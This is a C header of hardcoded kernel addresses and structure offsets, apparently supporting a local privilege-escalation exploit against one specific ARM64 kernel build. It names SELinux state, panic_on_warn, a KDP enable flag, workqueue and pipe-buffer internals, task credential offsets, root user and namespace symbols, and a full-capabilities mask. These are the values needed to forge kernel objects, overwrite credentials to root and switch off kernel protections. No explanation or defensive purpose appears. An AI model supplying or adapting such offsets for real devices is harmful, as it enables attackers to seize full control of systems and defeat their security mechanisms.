#ifndef OFFSETS_H_E2S
#define OFFSETS_H_E2S

#define STATIC_TIMER_SITE        0xffffffc008194ffcULL
#define TIMER_SITE_LOW21         0x194ffcULL
#define TIMER_ALLOC              0x108ULL

#define CRED_SITE_STATIC         0xffffffc0080e5e8cULL
#define CRED_REQ                 0xb0ULL
#define CRED_ALLOC               0xc0ULL
#define CRED_ALLOC_KDP           0xd0ULL

#define TASK_SITE_STATIC         0xffffffc0080acb7cULL
#define TASK_ALLOC_LOW21         0xacb7cULL
#define TASK_ALLOC_BYTES         0x12c0ULL

#define SELINUX_STATE_STATIC     0xffffffc00a5ea4a8ULL
#define PANIC_ON_WARN_STATIC     0xffffffc00a2eac00ULL
#define KDP_ENABLE_STATIC        0xffffffc0097eef18ULL
#define SYSTEM_UNBOUND_WQ_STATIC 0xffffffc00a2eac58ULL
#define UMH_EXEC_WORK_STATIC     0xffffffc0080d45a0ULL
#define ANON_PIPE_BUF_OPS_STATIC 0xffffffc00921eb10ULL
#define CREDS_FAST_HASH_STATIC   0xffffffc00a66e9f8ULL
#define ROOT_USER_STATIC         0xffffffc00a310a00ULL
#define INIT_USER_NS_STATIC      0xffffffc00a310770ULL
#define INIT_UCOUNTS_STATIC      0xffffffc00a3121d8ULL
#define INIT_GROUPS_STATIC       0xffffffc00a311d20ULL

#define KERNEL_VA_BASE           0xffffffc008000000ULL
#define LINEAR_MAP_BASE          0xffffff7f80000000ULL
#define VMEMMAP_BASE             0xfffffffe00000000ULL
#define MEMSTART_ADDR            0x80000000ULL
#define KERNEL_PHYS_LOAD         0xa8000000ULL

#define STRUCT_PAGE_SIZE         0x40ULL
#define PIPE_INFO_BUF_OFF        0xa8
#define PIPE_BUF_FAKE_OFF        0x28
#define WQ_DFL_PWQ_OFF           0x110
#define PWQ_POOL_OFF             0x00
#define PWQ_WQ_OFF               0x08
#define PWQ_WORK_COLOR_OFF       0x10
#define PWQ_NR_IN_FLIGHT_OFF     0x1c
#define PWQ_NR_ACTIVE_OFF        0x5c
#define PWQ_MAX_ACTIVE_OFF       0x60
#define POOL_WORKLIST_OFF        0x28
#define WORK_DATA_OFF            0x00
#define WORK_ENTRY_OFF           0x08
#define WORK_FUNC_OFF            0x18
#define OFF_TASK_CRED            0x838ULL
#define CRED_UID_OFF             0x4ULL
#define CRED_SECUREBITS_OFF      0x24ULL
#define FULLCAP                  0x1ffffffffffULL

#endif
